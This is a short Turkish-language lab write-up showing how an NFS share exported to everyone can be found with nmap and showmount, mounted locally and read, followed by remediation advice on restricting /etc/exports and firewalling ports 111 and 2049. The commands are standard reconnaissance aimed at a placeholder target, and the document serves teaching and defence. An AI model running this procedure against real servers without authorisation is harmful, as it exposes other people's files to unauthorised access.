
Temel Linux ve ağ dosya paylaşımı zafiyetini gösteren senaryo:

Misconfiguration-Yanlış Yapılandırma (Sadece şu IP adresleri veya şifreyi biliyorsa bağlansın'ın devre dışı bırakılması)


1) Hedefi tarayıp NFS servisini tespit et: <br>
nmap -p 111,2049 <Hedef_Ip>   <br>
Portların karşısında open yazan varsa NFS servisi çalışıyor demektir.<br>
111- Danışma portu <br>
2049- Danışmadan aldığımız oda numarasıyla gidiyoruz.  <br>

2)Sunucunun dışarıya açtığı paylaşımları listele: <br>
showmount -e <Hedef_Ip>  <br>

3)Paylaşılan dizinin yerel makineye bağlanması:<br>
mkdir /tmp/aktarim  <br>
 Daha sonra uzaktaki dizini kendi klasörüne bağla:  <br>
sudo mount -t nfs <Hedef_Ip>:/paylasilan_dizin  /tmp/aktarim <br>

4) Bağladığın dizindeki dosyaları incele, bilgileri bul: <br>
   Klasöre git: <br>
cd /tmp/aktarim <br>
   Dosyaları listele: <br>
ls -la <br>
   İçindeki metni oku: <br>
cat dosya_adi.txt <br> 
   <img width="1112" height="715" alt="Ekran görüntüsü 2026-12-06 184055" src="https://github.com/user-attachments/assets/ab1b5f58-a358-4f76-a34b-c9f24a1b990f" />
   <img width="837" height="572" alt="Ekran görüntüsü 2026-12-06 184630" src="https://github.com/user-attachments/assets/55f8b72b-d966-4ec2-ab8e-25ace448b29f" />


   !! Başında "." bulunan dosyalar sistem dosyalarıdır.

Çözüm Önerisi (Zafiyet Nasıl Kapatılır?): <br>
Bu açığı kapatmak için sistem yöneticisi sunucudaki /etc/exports ayar dosyasını düzenlemelidir. <br>
1- Herkese erişim izni veren yıldız (*) işaretini kaldırıp yerine sadece güvenilir IP adreslerini yazmalıyız. <br>
2- Sistemin en kritik klasörlerini (/root gibi) kesinlikle ağ paylaşımına açmamalıyız. <br>
3- Sadece dosya okunması gerekiyorsa paylaşımı "ro" (Read-Only / Salt Okunur) olarak ayarlamalıyız. <br>
4- Güvenlik duvarı (Firewall) üzerinden 111 ve 2049 numaralı portları dış dünyaya kapatıp sadece kendi yerel ağımıza açık bırakmalıyız.
